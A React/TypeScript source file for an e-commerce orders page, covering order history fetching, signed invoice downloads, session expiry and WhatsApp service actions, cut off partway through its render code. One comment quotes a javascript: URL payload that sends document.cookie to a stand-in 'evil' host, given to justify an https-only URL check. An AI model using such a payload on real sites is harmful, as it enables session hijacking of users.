import React, { useEffect, useRef, useState } from 'react';

import PageMeta from '../PageMeta';
import Breadcrumbs from '../Breadcrumbs';
import RotatingHero from '../RotatingHero';
import PillButton from '../PillButton';
// The MODULE is the mockable seam, and the boolean is read as a property access INSIDE the
// render body - never captured in a module-scope const. An ESM const cannot be spied and
// vi.stubEnv runs strictly after module evaluation, which is exactly why API_BASE below is not
// overridable today. There is deliberately no local alias either: two names for one fact.
import { featureFlags } from '../../config/featureFlags';
import { clearSession, getSession, restoreSession } from '../../lib/customerAuth';
import { stashCustomerMenuAction, takeCustomerMenuAction, sendCustomerMenuAction } from '../../lib/customerMenuActions';
import type { CustomerMenuAction } from '../../lib/customerMenuActions';
import { customerMenuNotice } from '../../lib/customerMenuNotices';
import { formatPaiseINR } from '../../lib/money';
import { PAYMENT_STATUS_LABEL, PAYMENT_STATUS_NOTE } from '../../lib/orderStatusLabels';
import OrderActionIcon from './OrderActionIcon';
import OrderActionsMenu from './OrderActionsMenu';
import CustomerDues from './CustomerDues';
import CustomerOrderRequests, { useCustomerOrderRequests, type ServicePayment } from './CustomerOrderRequests';
import SubmitRequestJourney from './SubmitRequestJourney';
import OrderInvoiceChooser from './OrderInvoiceChooser';
import PublicNotice from '../public/PublicNotice';
import PolicyDetails from '../public/PolicyDetails';
import { ORDERS_POLICY_DETAILS } from '../../content/publicPolicyDetails';
import { publicActionText } from '../../lib/publicActionNotices';
import { usePublicToast } from '../public/PublicToastProvider';
import { orderRequestById, orderRequestFromHash, preserveOrderRequest, selectedOrderNumberFromHash, takeOrderRequest, type OrderRequestId } from '../../lib/orderRequestSelection';
import { whatsappServiceLink } from '../../config/whatsappServiceEntries';

/**
 * /orders — what a customer has bought from us, and what each payment is doing.
 *
 * RENAMED FROM [retired public path] ON OWNER INSTRUCTION, label and URL together. UNVERIFIED IN
 * THIS PASS, and carried forward as a claim rather than restated as fact: the old path is
 * must be verified against the current Amplify custom rules before any URL retirement;
 * and the same change repointed a FROZEN_EXTERNAL entry printed inside a DLT-approved SMS
 * template that cannot be edited. The route this page serves is unchanged by this rebuild, so
 * nothing here can break that redirect - but nobody re-measured it against the live Amplify app
 * while writing this, so do not treat the 301 as measured.
 *
 * FOUR REGISTRY LISTS HAVE TO AGREE OR THE SUITE FAILS. '/orders' must be in the EXACT-MATCH
 * allowlist in _app.tsx (:523) or this renders an empty body with HTTP 200 - a 404 that does not
 * look like one; in PUBLIC_EXACT in scripts/generate-sitemap.js (:44); and as both path and name
 * in config/public-pages.json (:107), whose description must stay BYTE-IDENTICAL to the one in
 * _app.tsx. trailingSlash means the URL is /orders/. All four are already in step and this
 * rebuild changes none of them.
 *
 * THE PAGE IS PUBLIC AND INDEXED, WHICH IS A CONSTRAINT ON THE FIRST RENDER. /orders is in
 * PUBLIC_PAGE_META, the sitemap allowlist and public-pages.json, and generate-sitemap.js refuses
 * a URL that is both allowlisted and blocked - so there is no noindex here, and the static export
 * is a real public page. Personal order data remains client-only and is never emitted into the
 * static artifact. Authentication is not rendered here: on hydration, a missing customer session
 * redirects immediately to /auth?return=/orders/. /auth owns the complete phone/OTP flow.
 *
 * WHAT THIS PAGE DOES NOT CLAIM. It lists paid website orders, read from one bounded query over
 * the caller's own partition. It is not a tracker for a request or a booking, and the empty state
 * says so rather than asserting that nothing was bought - a captured payment can leave no order
 * row at all (finalization stages PURCHASED_SNAPSHOT_MISSING and returns before the order write),
 * and no later writer creates one. Phase 3 cannot repair that; the repair is on the money path.
 *
 * ONE ORDERS PAGE. Every purchase channel opens only the compact history.
 * There is no individual-order screen, expanded receipt, itemized amount,
 * delivery address or channel tag. Old ?o= URLs sanitize to the history without
 * opening details. Backend payment, ownership and invoice records remain intact.
 */

const API_BASE = process.env.NEXT_PUBLIC_API_BASE || 'https://wecare.digital/api';
const MY_ORDERS_URL = `${ API_BASE }/ecommerce/my-orders`;
const MY_INVOICE_URL = `${ API_BASE }/ecommerce/my-invoice`;
const REQUEST_SUMMARIES_URL = `${ API_BASE }/ecommerce/checkout`;
const PROFILE_URL = `${ API_BASE }/customer/profile`;

/**
 * How long after an empty FIRST page we ask once more. The arrival path that needs it is real:
 * cart.tsx's terminal rail links straight here after a payment, and the index is eventually
 * consistent, so a just-created order can be briefly absent. One extra read per visit, no poll.
 */
const RECHECK_DELAY_MS = 4000;

/** One page is 20 server-side; the request sends no `limit` and takes that default. */
interface OrderRow {
  orderNumber: string;
  referenceId: string;
  /** INT epoch SECONDS, UTC. Formatted in the browser so an IST reader sees their own day. */
  createdAt: number | null;
  amountPaise: number | null;
  currency: string;
  currencyUnexpected: boolean;
  /** payment_status canonical. '' when unmappable. Never a raw provider spelling. */
  status: string;
}

interface OrdersResponse {
  orders?: OrderRow[];
  cursor?: string;
}

/** A single history table, without per-order detail views. */
type View = 'loading' | 'ready' | 'empty' | 'error';
type Failure = 'rate' | 'unavailable';

type AlertSource = 'orders' | 'link' | 'pagination' | 'invoice' | 'service' | 'copy';
interface OrdersAlert { source: AlertSource; message: string; key?: string; tone?: 'info' | 'error'; }

type Outcome =
  | { kind: 'ok'; data: OrdersResponse }
  | { kind: 'expired' }
  | { kind: 'rate' }
  | { kind: 'unavailable' };

type LinkOutcome = 'ok' | 'expired' | 'ignored';

/**
 * The §3.6 map, keyed on the CANONICAL word and nothing else, now shared with the order page
 * from `lib/orderStatusLabels` so the two screens cannot word one payment state two ways. The
 * mapping from 'PAYMENT_PAID', 'paid' and 'completed' happened once, on the server, in
 * payment_status. Re-introducing any of those spellings here would be the frontend starting a
 * sixth vocabulary.
 */
const STATUS_LABEL = PAYMENT_STATUS_LABEL;
const STATUS_NOTE = PAYMENT_STATUS_NOTE;

/** The two states that read as firm rather than advisory. A weight step, never a hue. */
const STATUS_FIRM = new Set( [ 'captured', 'refunded' ] );

/**
 * An ALIAS, never a second Set. The states that are financially settled are exactly the states
 * an invoice can exist for, so this is the same fact twice and not a coincidence worth
 * duplicating - two identical payment-vocabulary sets with nothing forcing them to agree is how
 * a vocabulary starts drifting. If they ever legitimately diverge (a rank that is firm but not
 * invoiceable), split them THEN and add a test naming the difference.
 */
const INVOICE_ELIGIBLE = STATUS_FIRM;

function dateLabel ( createdAt: number | null ): string {
  if ( createdAt === null || !Number.isFinite( createdAt ) ) return '';
  return new Date( createdAt * 1000 )
    .toLocaleDateString( 'en-IN', { day: 'numeric', month: 'short', year: 'numeric' } );
}

/**
 * Stable row identity. A pure module-scope function, which
 * the styled-jsx rule permits (only JSX may not be hoisted out of the return tree).
 *
 * It is NEVER empty, which is the whole reason it is separate from the invoice map's key: a row
 * with no `orderNumber` and no `referenceId` still has a date, an amount and a status
 * worth reading. Behaviourally identical to the old React key
 * (`referenceId || orderNumber || index`) - only the final fallback differs, and both are unique
 * among siblings, which is all a key must be.
 */
const rowKey = ( order: OrderRow, index: number ) =>
  order.referenceId || order.orderNumber || `row-${ index }`;

/** Per-row invoice request state, never a second receipt display. */
type InvoiceState = 'idle' | 'busy' | 'none' | 'failed' | 'rate';

/**
 * `fetchInvoiceUrl`'s return type, and `kind` is NOT the same vocabulary as `InvoiceState`:
 * 'ok' is an outcome with no resting state (the row returns to 'idle' once the download fires)
 * and 'expired' never becomes a cell at all, because it unmounts the table. Keeping the two
 * separate is what stops a later edit rendering a cell for an outcome that has no cell.
 */
type InvoiceOutcome =
  | { kind: 'ok'; url: string }
  | { kind: 'none' }        // available:false, 400, 403, 404, or a 200 that is not JSON - terminal
  | { kind: 'rate' }        // 429
  | { kind: 'failed' }      // !response.ok, a network rejection, or an unsigned url
  | { kind: 'expired' };    // 401 - the caller runs expire(); it never reaches a cell

/**
 * Mirrors `receipt_links.is_permanent_public_url`'s own marker set
 * (lambda_utils/receipt_links.py), so the two sides cannot drift when the signer changes.
 */
const SIGNED_MARKERS = [ 'X-Amz-Signature=', 'X-Amz-Credential=', 'Signature=', 'Expires=' ];

/**
 * A TYPE PREDICATE (`url is string`), not a boolean, and the signature is load-bearing: the
 * caller assigns the guarded value straight into InvoiceOutcome's `ok` arm, which is
 * `{ kind: 'ok'; url: string }`. A boolean-returning guard narrows nothing, so `body.url` would
 * still be `unknown` at the return and `tsc --noEmit` under strict would fail TS2322.
 *
 * WHY THE SCHEME IS TESTED AND NOT JUST THE SIGNATURE. The value is assigned to `a.href` and
 * then clicked, so it is an execution surface rather than just a link. A marker-only predicate
 * accepts `javascript:void(fetch('https://evil/?c='+document.cookie))` with an `Expires=`
 * comment stapled on, and clicking an anchor with a javascript: href runs it in this origin,
 * where the customer's session lives. The server's `assert_not_permanent` is no help here:
 * `is_permanent_public_url` returns False for anything not starting with 'http', so it passes a
 * non-http string THROUGH as "not permanent". `http://` is excluded too - a signed URL over
 * plaintext hands the grant to any observer, and S3 presigned URLs are https in this account.
 */
function isSignedHttpsUrl ( url: unknown ): url is string {
  return typeof url === 'string'
    && url.startsWith( 'https://' )
    && SIGNED_MARKERS.some( marker => url.includes( marker ) );
}

/**
 * This function's BODY IS the error table, which is why it is written out rather than delegating
 * to a guard somewhere else: the terminal-status set is spelled exactly once, here.
 *
 * 400, 403 and 404 are terminal rather than retryable, and none of the three is clearable by
 * clicking: a 400 is a defect in the body we just built and a retry re-sends it byte-identical,
 * a 403 is a missing or mis-qualified grant, and a 404 means the route is not where we think it
 * is. A 200 whose body is not JSON says the same thing. An affordance that invites a loop it can
 * never win is worse than a flat statement.
 *
 * Nothing on this path logs. The URL is a bearer grant.
 */
async function fetchInvoiceUrl (
  token: string, referenceId: string, createdAt: number, serviceReferenceId?: string,
): Promise<InvoiceOutcome> {
  let response: Response;
  try
  {
    response = await fetch( MY_INVOICE_URL, {
      method: 'POST',
      headers: { 'content-type': 'application/json', authorization: `Bearer ${ token }` },
      body: JSON.stringify( { referenceId, createdAt, format: 'png', ...( serviceReferenceId ? { serviceReferenceId } : {} ) } ),
    } );
  }
  catch
  {
    return { kind: 'failed' };          // network rejection - recoverable, offers Try again
  }

  if ( response.status === 401 ) return { kind: 'expired' };
  if ( response.status === 429 ) return { kind: 'rate' };
  if ( response.status === 400 || response.status === 403 || response.status === 404 )
  {
    return { kind: 'none' };
  }
  if ( !response.ok ) return { kind: 'failed' };   // 5xx and anything else - recoverable

  let data: unknown;
  try { data = await response.json(); }
  catch { return { kind: 'none' }; }

  const body = ( data ?? {} ) as { available?: unknown; url?: unknown };
  if ( body.available !== true ) return { kind: 'none' };
  if ( !isSignedHttpsUrl( body.url ) ) return { kind: 'failed' };
  return { kind: 'ok', url: body.url };
}

/**
 * Only ever called with an outcome of kind 'ok', i.e. a url that already passed
 * `isSignedHttpsUrl` inside `fetchInvoiceUrl` - so the guard runs BEFORE createElement and the
 * element never exists carrying an unvalidated href.
 *
 * THERE IS NO `download` ATTRIBUTE, and that is a decision. `receipt_links.signed_url` bakes
 * `attachment; filename="..."` INTO the signature, so S3 already returns the header that makes
 * the browser download rather than navigate, under the server's own sanitised name. The
 * attribute would be a second, unverified source of truth for the same fact - and `download` is
 * same-origin-only, so a cross-origin response (which a presigned S3 URL is) makes the browser
 * ignore it and honour Content-Disposition anyway. The downloaded file's name is owned entirely
 * by the Lambda, which is also where the sanitisation lives.
 *
 * A synthetic anchor rather than `location.assign`: deterministic, keeps the page mounted, and
 * directly assertable by spying on HTMLAnchorElement.prototype.click. Rejected: rendering a real
 * <a href> after a successful fetch - two taps for a one-tap action, and it would leave a live
 * bearer grant sitting in the DOM.
 */
function triggerDownload ( url: string ) {
  const anchor = document.createElement( 'a' );
  anchor.href = url;
  anchor.rel = 'noopener';
  document.body.appendChild( anchor );
  anchor.click();
  anchor.remove();
}

/**
 * Best-effort keyboard-copy recovery for browsers without a Clipboard API or
 * when writeText is denied. Report success ONLY when the identifier was
 * actually selected; do not claim "Selected" after a failed selection.
 * This helper never throws, even when selection APIs are unavailable.
 */
function selectText ( el: HTMLElement | null ): boolean {
  if ( !el?.textContent?.trim() ) return false;
  try
  {
    const range = document.createRange();
    range.selectNodeContents( el );
    const selection = window.getSelection?.();
    if ( !selection ) return false;
    selection.removeAllRanges();
    selection.addRange( range );
    return selection.toString().trim() === el.textContent.trim();
  }
  catch
  {
    return false;
  }
}

async function ensureCustomerLink ( token: string ): Promise<LinkOutcome> {
  try
  {
    const response = await fetch( PROFILE_URL, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Accept: 'application/json',
        Authorization: `Bearer ${ token }`,
      },
      // Empty body is the existing authenticated profile bootstrap. It claims an
      // evidence-backed WhatsApp-first contact and promotes NEEDS_CUSTOMER_LINK orders.
      body: JSON.stringify( {} ),
    } );
    if ( response.status === 401 ) return 'expired';
    return response.ok ? 'ok' : 'ignored';
  }
  catch
  {
    // Order history is still readable if profile linking is temporarily unavailable.
    return 'ignored';
  }
}

async function fetchOrders ( token: string, cursor: string ): Promise<Outcome> {
  try
  {
    const response = await fetch( MY_ORDERS_URL, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Accept: 'application/json',
        Authorization: `Bearer ${ token }`,
      },
      // The body allowlist is {limit, cursor} and nothing else - any other key is a 400.
      body: JSON.stringify( cursor ? { cursor } : {} ),
    } );
    // A 401 is the normal end of an hour-long token, not a fault. It is handled as a return to
    // the signed-out state with the expiry line, never as the error state.
    if ( response.status === 401 ) return { kind: 'expired' };
    if ( response.status === 429 ) return { kind: 'rate' };
    if ( !response.ok ) return { kind: 'unavailable' };
    const data = ( await response.json() ) as OrdersResponse;
    return { kind: 'ok', data };
  }
  catch
  {
    return { kind: 'unavailable' };
  }
}

export default function OrdersPage (): React.ReactElement {
  const [ view, setView ] = useState<View>( 'loading' );
  const [ token, setToken ] = useState( '' );
  const [ requestSelection, setRequestSelection ] = useState<OrderRequestId | null>( null );
  const [ submitOrderNumber, setSubmitOrderNumber ] = useState( '' );
  const [ requestRevision, setRequestRevision ] = useState( 0 );
  const [ invoiceChoice, setInvoiceChoice ] = useState<{ order: OrderRow; initialRef: string } | null>( null );
  const requestPanel = useRef<HTMLDivElement>( null );
  const selectedRequest = orderRequestById( requestSelection );
  const requestLink = selectedRequest && selectedRequest.id !== 'submit-request' ? whatsappServiceLink( selectedRequest.id ) : undefined;
  const [ orders, setOrders ] = useState<OrderRow[]>( [] );
  const [ duesOpen, setDuesOpen ] = useState( false );
  const { rows: requestSummaries, payments: servicePayments } = useCustomerOrderRequests(
    REQUEST_SUMMARIES_URL, token, orders.map( order => order.orderNumber ).join( ',' ), requestRevision,
  );
  const [ cursor, setCursor ] = useState( '' );
  const [ rechecked, setRechecked ] = useState( false );
  const [ loadingMore, setLoadingMore ] = useState( false );
  const hasPaginatedRef = useRef( false );
  /** Keyed on `order.referenceId`, written by `downloadInvoice` and read in the row locals. */
  const [ invoiceState, setInvoiceState ] = useState<Record<string, InvoiceState>>( {} );
  const { showToast, hideToast } = usePublicToast();
  const inviteToastId = useRef( 0 );
  const copyRequestId = useRef( 0 );
  // One actionable inline failure across invoices, Orders, invitations and copy
  // fallback. Passive refresh failures cannot bury a direct WhatsApp action error.
  const [ ordersAlert, setOrdersAlert ] = useState<OrdersAlert | null>( null );
  const [ inviteBusy, setInviteBusy ] = useState( false );
  const inviteInFlight = useRef( false );

  const liveRef = useRef( true );
  useEffect( () => {
    liveRef.current = true;
    return () => { liveRef.current = false; };
  }, [] );

  // Copy stays visible for every real order identifier. Clipboard availability
  // differs across browsers; hiding the button was hiding the fallback too.
  // This page renders customer orders only after client-side authentication,
  // so no session or private data is exposed in the static first render.

  /**
   * A real clipboard write shows ONE short global toast. If the Clipboard API
   * is unavailable or permission is denied, try selecting only the actual
   * identifier and leave a persistent keyboard-copy instruction. Never claim
   * the text was selected if the browser refused selection too.
   */
  const copyId = async ( value: string, index: number ) => {
    const requestId = ++copyRequestId.current;
    setOrdersAlert( current => current?.source === 'copy' ? null : current );
    try
    {
      if ( !navigator.clipboard?.writeText ) throw new Error( 'Clipboard unavailable' );
      await navigator.clipboard.writeText( value );
      // The user may have tapped another Copy or navigated away meanwhile.
      if ( !liveRef.current || requestId !== copyRequestId.current ) return;
      showToast( 'success' );
    }
    catch
    {
      if ( !liveRef.current || requestId !== copyRequestId.current ) return;
      const selected = selectText( document.getElementById( `ord-id-${ index }` ) );
      setOrdersAlert( {
        source: 'copy',
        tone: selected ? 'info' : 'error',
        message: publicActionText( selected ? 'blocked' : 'failure' ),
      } );
    }
  };

  /**
   * One switch over the outcome, and the `default` arm is the exhaustiveness MECHANISM rather
   * than decoration. TypeScript checks a switch for exhaustiveness only when something forces
   * it; this function returns Promise<void> and nothing consumes the switch, so without
   * `const unhandled: never = outcome` a sixth outcome compiles clean and leaves the row stuck
   * on 'busy' forever. `void unhandled` is there so the binding is not an unused local.
   */
  const dismissAlertFor = ( source: AlertSource, key?: string ) => {
    setOrdersAlert( current => current?.source === source && ( !key || current.key === key )
      ? null : current );
  };

  const downloadInvoice = async ( order: OrderRow, serviceRef?: string ) => {
    // The map's key. SAME NAME and same expression as the row callback's local, deliberately:
    // this writes the map and the render reads it, so one grep finds both sides.
    const invoiceKey = serviceRef || order.referenceId;
    if ( !token || !order.referenceId || !invoiceKey || !Number.isInteger( order.createdAt ) ) return;
    dismissAlertFor( 'invoice', invoiceKey );
    setInvoiceState( prev => ( { ...prev, [ invoiceKey ]: 'busy' } ) );
    const outcome = await fetchInvoiceUrl( token, order.referenceId, order.createdAt as number, serviceRef );
    if ( !liveRef.current ) return;
    switch ( outcome.kind )
    {
      case 'expired': expire(); return;           // unmounts the table; no row state to set
      case 'ok':
        triggerDownload( outcome.url );
        setInvoiceState( prev => ( { ...prev, [ invoiceKey ]: 'idle' } ) );
        dismissAlertFor( 'invoice', invoiceKey );
        return;
      case 'none':
        setInvoiceState( prev => ( { ...prev, [ invoiceKey ]: 'none' } ) );
        setOrdersAlert( { source: 'invoice', key: invoiceKey,
          message: publicActionText( 'blocked' ) } );
        return;
      case 'rate':
        setInvoiceState( prev => ( { ...prev, [ invoiceKey ]: 'rate' } ) );
        setOrdersAlert( { source: 'invoice', key: invoiceKey,
          message: publicActionText( 'blocked' ) } );
        return;
      case 'failed':
        setInvoiceState( prev => ( { ...prev, [ invoiceKey ]: 'failed' } ) );
        setOrdersAlert( { source: 'invoice', key: invoiceKey,
          message: publicActionText( 'failure' ) } );
        return;
      default: { const unhandled: never = outcome; void unhandled; return; }
    }
  };

  /**
   * The 4-second window is DERIVED, not stored. A boolean set from inside an effect is the
   * react-hooks/set-state-in-effect shape PageTopBand works around with a timeout; there is
   * nothing to store here, because "we are between an empty first page and its one re-ask" is
   * exactly `view === 'empty' && !rechecked`.
   */
  const checking = view === 'empty' && !rechecked && !!token;

  const expire = () => {
    clearSession();
    setToken( '' );
    setOrders( [] );
    setCursor( '' );
    setSubmitOrderNumber( '' );
    setInvoiceChoice( null );
    window.location.replace( preserveOrderRequest( '/auth?return=/orders/', window.location.hash ) );
  };

  const finishSubmitRequest = () => {
    setSubmitOrderNumber( '' );
    setRequestSelection( null );
    window.history.replaceState( window.history.state, '', '/orders/' );
    setRequestRevision( value => value + 1 );
  };

  const openSubmitRequest = ( number: string ) => {
    setDuesOpen( false );
    setInvoiceChoice( null );
    setRequestSelection( null );
    setSubmitOrderNumber( number );
    dismissAlertFor( 'service' );
    window.history.replaceState( window.history.state, '', '/orders/#order=' + encodeURIComponent( number ) );
  };

  const openInvoiceChoice = ( order: OrderRow, initialRef = '' ) => {
    setInvoiceChoice( { order, initialRef } );
    setRequestRevision( value => value + 1 );
  };

  const openDues = () => {
    setSubmitOrderNumber( '' );
    setInvoiceChoice( null );
    setDuesOpen( true );
    setRequestSelection( null );
    setOrdersAlert( current => current?.source === 'service' ? null : current );
  };

  const signOut = () => {
    clearSession();
    window.location.replace( '/auth/' );
  };

  const presentInviteResult = ( kind: 'accepted' | 'failed' | 'blocked' ) => {
    const notice = customerMenuNotice( kind );
    if ( notice.error ) {
      // Both a blocked Contribute payment request and an uncertain send share the
      // same customer-facing failure text and persistent inline warning.
      // Never report an unavailable Contribute send as accepted. Clear only
      // this invitation's pending toast, not a newer user copy toast.
      hideToast( inviteToastId.current );
      setOrdersAlert( { source: 'service', message: notice.message } );
    } else {
      dismissAlertFor( 'service' );
      inviteToastId.current = showToast( 'whatsappAccepted', { ownerId: inviteToastId.current } );
    }
  };

  // Orders-row actions must work on the current page without relying on a
  // reload. One in-flight guard prevents double taps from sending twice.
  const dispatchInvite = ( action: CustomerMenuAction ) => {
    if ( !token || inviteInFlight.current ) return;
    inviteInFlight.current = true;
    setInviteBusy( true );
    dismissAlertFor( 'service' );
    inviteToastId.current = showToast( 'processing', { durationMs: 0 } );
    void ( async () => {
      try {
        const result = await sendCustomerMenuAction( action, token );
        if ( !liveRef.current ) return;
        if ( result.kind === 'expired' ) {
          // Preserve this explicit click across a new sign-in, once only.
          stashCustomerMenuAction( action );
          expire();
          return;
        }
        presentInviteResult( result.kind );
      } catch {
        if ( liveRef.current ) presentInviteResult( 'failed' );
      } finally {
        inviteInFlight.current = false;
        if ( liveRef.current ) setInviteBusy( false );
      }
    } )();
  };

  const applyFirstPage = ( data: OrdersResponse ) => {
    const rows = data.orders || [];
    setOrders( rows );
    setCursor( String( data.cursor || '' ) );
    dismissAlertFor( 'orders' );
    setView( rows.length === 0 ? 'empty' : 'ready' );
  };

  const applyFailure = ( kind: Failure ) => {
    setOrdersAlert( current => current?.source === 'service' ? current : {
      source: 'orders',
      message: publicActionText( kind === 'rate' ? 'blocked' : 'failure' ),
    } );
    setView( 'error' );
  };

  // The mount effect owns the customer gate. /orders never renders a second sign-in surface:
  // a missing or unrestorable customer session goes straight to the canonical /auth route.
  useEffect( () => {
    let live = true;
    ( async () => {
      // Service actions are queued ONLY by an explicit menu-click handler in
      // sessionStorage, never by a query string. Strip old ?service= links without
      // sending anything: opening a URL must not trigger a WhatsApp template.
      const params = new URLSearchParams( window.location.search );
      if ( params.has( 'o' ) || params.has( 'service' ) ) {
        // Legacy links go to the history, not an individual order.
        window.history.replaceState( window.history.state, '', '/orders/' );
      }
      try { window.sessionStorage.removeItem( 'wecare.pendingOrderView' ); } catch { /* storage disabled */ }
      let session = getSession();
      if ( !session )
      {
        try { session = await restoreSession(); }
        catch { session = null; }
      }
      if ( !live ) return;
      if ( !session )
      {
        window.location.replace( preserveOrderRequest( '/auth?return=/orders/', window.location.hash ) );
        return;
      }
      setToken( session.accessToken );
      const selection = takeOrderRequest();
      const requestedNumber = selectedOrderNumberFromHash( window.location.hash );
      if ( requestedNumber ) setSubmitOrderNumber( requestedNumber );
      else if ( selection ) setRequestSelection( selection );

      // Start the authorised history request FIRST, before either an explicit
      // Meta invitation or the background profile bootstrap can compete for the
      // browser's connection/CPU budget. Never prefetch another customer's data.
      setView( 'loading' );
      const firstPagePromise = fetchOrders( session.accessToken, '' );

      // Consume the one-use intent before sending, without gating order history
      // on the Meta template round-trip or the Flow's data exchange.
      const serviceAction = takeCustomerMenuAction();
      if ( serviceAction ) {
        dismissAlertFor( 'service' );
        inviteInFlight.current = true;
        setInviteBusy( true );
        inviteToastId.current = showToast( 'processing', { durationMs: 0 } );
        void sendCustomerMenuAction( serviceAction, session.accessToken )
          .then( result => {
            if ( !live ) return;
            if ( result.kind === 'expired' ) {
              stashCustomerMenuAction( serviceAction );
              expire();
              return;
            }
            presentInviteResult( result.kind );
          } )
          .catch( () => {
            if ( live ) presentInviteResult( 'failed' );
          } )
          .finally( () => {
            inviteInFlight.current = false;
            if ( live ) setInviteBusy( false );
          } );
      }

      // The bootstrap may promote WhatsApp-first orders; run it concurrently
      // with the first read instead of holding the table behind the profile write.
      const linkPromise = ensureCustomerLink( session.accessToken );
      const outcome = await firstPagePromise;
      if ( !live ) return;
      if ( outcome.kind === 'ok' ) applyFirstPage( outcome.data );
      else if ( outcome.kind === 'expired' ) { expire(); return; }
      else applyFailure( outcome.kind );

      const linkOutcome = await linkPromise;
      if ( !live ) return;
      if ( linkOutcome === 'expired' ) { expire(); return; }
      if ( linkOutcome === 'ignored' && outcome.kind === 'ok' ) {
        setOrdersAlert( current => current?.source === 'service' ? current : {
          source: 'link', message: publicActionText( 'failure' ),
        } );
      }

      // Link promotion can change the list. Refresh once, but never reset a
      // customer who has started paging through older orders.
      if ( linkOutcome !== 'ok' || outcome.kind !== 'ok' || hasPaginatedRef.current ) return;
      const linkedOutcome = await fetchOrders( session.accessToken, '' );
      if ( !live || hasPaginatedRef.current ) return;
      if ( linkedOutcome.kind === 'expired' ) { expire(); return; }
      if ( linkedOutcome.kind !== 'ok' ) return;
      const before = outcome.data;
      const after = linkedOutcome.data;
      if ( ( before.cursor || '' ) !== ( after.cursor || '' )
        || JSON.stringify( before.orders || [] ) !== JSON.stringify( after.orders || [] ) ) {
        applyFirstPage( after );
      }
    } )();
    return () => { live = false; };
  }, [] );

  /**
   * The one-shot re-ask, in its own effect WITH a clearTimeout cleanup. Without the cleanup,
   * leaving the page inside the window still fires a request against a token the page no longer
   * holds and then sets state on an unmounted tree. Keyed on `view === 'empty'`, which is a
   * FIRST-PAGE condition: an empty page returned from a cursor leaves `view` at 'ready' and so
   * cannot enter this branch, which is exactly the distinction between "I have nothing" and "I
   * reached the end of a page".
   */
  useEffect( () => {
    if ( view !== 'empty' || rechecked || !token ) return undefined;
    let live = true;
    const timer = window.setTimeout( () => {
      ( async () => {
        const outcome = await fetchOrders( token, '' );
        if ( !live ) return;
        setRechecked( true );
        if ( outcome.kind === 'ok' ) applyFirstPage( outcome.data );
        else if ( outcome.kind === 'expired' ) expire();
        else applyFailure( outcome.kind );
      } )();
    }, RECHECK_DELAY_MS );
    return () => { live = false; window.clearTimeout( timer ); };
  }, [ view, rechecked, token ] );

  const loadMore = async () => {
    if ( !token || !cursor || loadingMore ) return;
    hasPaginatedRef.current = true;
    setLoadingMore( true );
    dismissAlertFor( 'pagination' );
    const outcome = await fetchOrders( token, cursor );
    if ( !liveRef.current ) return;
    setLoadingMore( false );
    if ( outcome.kind === 'expired' ) { expire(); return; }
    if ( outcome.kind !== 'ok' )
    {
      // The rows already on screen stay, and so does the button, so a second tap retries. An
      // error view here would throw away a list the customer is reading over a pagination hiccup.
      setOrdersAlert( { source: 'pagination',
        message: publicActionText( outcome.kind === 'rate' ? 'blocked' : 'failure' ) } );
      return;
    }
    const rows = outcome.data.orders || [];
    setOrders( prev => [ ...prev, ...rows ] );
    // An empty cursored page appends nothing and drops the button, silently: DynamoDB hands out
    // a cursor whenever a query stops at Limit, so a customer with exactly 20 orders gets one.
    // There is no "no more orders" message, because there is nothing to tell them.
    setCursor( String( outcome.data.cursor || '' ) );
  };

  useEffect( () => {
    const onHashChange = () => {
      const selected = orderRequestFromHash( window.location.hash );
      void takeOrderRequest();
      setSubmitOrderNumber( selectedOrderNumberFromHash( window.location.hash ) || '' );
      setInvoiceChoice( null );
      setDuesOpen( false );
      setRequestSelection( selected );
    };
    window.addEventListener( 'hashchange', onHashChange );
    return () => window.removeEventListener( 'hashchange', onHashChange );
  }, [] );

  const signedIn = Boolean( token );
  useEffect( () => {
    if ( signedIn && ( requestSelection || submitOrderNumber ) && requestPanel.current ) {
      requestPanel.current.focus( { preventScroll: true } );
      requestPanel.current.scrollIntoView( { block: 'start' } );
    }
  }, [ signedIn, requestSelection, submitOrderNumber ] );


  return (
    <>
      <PageMeta
        title="Your orders"
        description="Your orders, payment status and invoices in one place."
        path="/orders/"
      />
      { /* Orders has one canonical URL. Historical incoming order selectors are
           consumed and removed before they can become new outgoing links. */ }
      <RotatingHero
        badgeLabel="Orders"
        compact
        frame="Your"
        words={ [
          { word: 'orders', tint: '#e0f7c8', dot: '#3da35a' },
          { word: 'payments', tint: '#dbeafe', dot: '#2563eb' },
          { word: 'invoices', tint: '#ede9fe', dot: '#9849e8' },
        ] }
        sub="Purchases, payments and invoices."
        ariaLabel="Your orders"
      >
        { /* The band owns the h1, the <main>, both header clearances, the measure, the gutters
             and the 'Inter' stack. Nothing below re-declares any of them, and nothing
             conversion-shaped - no button, link or price - goes inside the band itself. */ }
        <div className="ord-page">
          {/* THE VISIBLE BREADCRUMB mirroring _app.tsx's BreadcrumbList for /orders/:
              Home -> 'Orders' (the exact PUBLIC_PAGE_META name). It is page furniture, not a
              conversion control, so it sits at the top of the band content without breaking the
              "nothing conversion-shaped in the band" rule. No page-level JSON-LD - _app.tsx owns
              the single BreadcrumbList for this PUBLIC_PAGE_META route. */}
          <Breadcrumbs items={ [ { label: 'Home', href: '/' }, { label: 'Orders' } ] } />

          {/* Exactly one persistent, contextual error. The single global
              WhatsApp-style toast belongs to PublicToastProvider, not each page. */}
          { ordersAlert && (
            <div className="ord-inline-rail">
              <PublicNotice mode="inline" tone={ ordersAlert.tone ?? 'error' } message={ ordersAlert.message } />
            </div>
          ) }

          { view === 'error' && (
            <div className="ord-gate">
              <button
                type="button"
                className="ord-quiet"
                onClick={ () => {
                  if ( !token ) return;
                  dismissAlertFor( 'orders' );
                  setView( 'loading' );
                  ( async () => {
                    const outcome = await fetchOrders( token, '' );
                    if ( !liveRef.current ) return;
                    if ( outcome.kind === 'ok' ) applyFirstPage( outcome.data );
                    else if ( outcome.kind === 'expired' ) expire();
                    else applyFailure( outcome.kind );
                  } )();
                } }
              >
                Try again
              </button>
            </div>
          ) }

          { signedIn && (
            <div className="ord-shell">
              { /* Account details stay private; Subscribe remains in the actions menu. */ }

              { /* RIGHT: the order history. The list and the empty state are alternatives and
                   never render together. */ }
              <div className="ord-main">
                { duesOpen && <CustomerDues key={ token } endpoint={ REQUEST_SUMMARIES_URL } token={ token }
                  onClose={ () => setDuesOpen( false ) } onExpired={ expire } /> }
                { submitOrderNumber && (
                  <div ref={ requestPanel } tabIndex={ -1 } className="ord-request-action">
